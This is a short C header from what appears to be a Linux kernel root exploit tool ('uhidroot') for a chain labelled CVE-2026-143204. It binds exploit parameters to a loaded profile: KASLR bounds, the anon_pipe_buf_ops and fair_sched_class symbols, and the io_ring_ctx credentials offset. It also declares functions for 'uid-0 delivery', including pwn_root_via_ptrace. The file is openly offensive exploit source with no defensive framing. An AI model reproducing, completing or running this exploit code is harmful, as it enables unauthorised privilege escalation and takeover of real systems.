/*
 * Runtime parameter bindings for the CVE-2026-143204 UAR chain.
 * Every value comes from the loaded profile; nothing kernel-specific is compiled in.
 */
#ifndef UHIDROOT_UAR_PARAMS_H
#define UHIDROOT_UAR_PARAMS_H

#include "profile.h"

extern struct uar_profile g_profile;

#define DISTINCT_ANON_PIPE_BUF_OPS (g_profile.sym_anon_pipe_buf_ops)
#define DISTINCT_KASLR_ALIGN      (g_profile.kaslr_align)
#define DISTINCT_KASLR_MAX        (g_profile.kaslr_max)
#define CRED_IO_RING_CTX_SQ_CREDS_OFFSET (g_profile.io_ring_ctx_sq_creds_off)
#define CRED_SCHED_CLASS_FAIR     (g_profile.sym_fair_sched_class)

/* Implemented by tool.c / dirtywrap.c: final uid-0 delivery after Stage B. */
int uar_deliver_root(void);
int pwn_root_via_ptrace(void);
void tool_log_flat(const char *line);

#endif /* UHIDROOT_UAR_PARAMS_H */
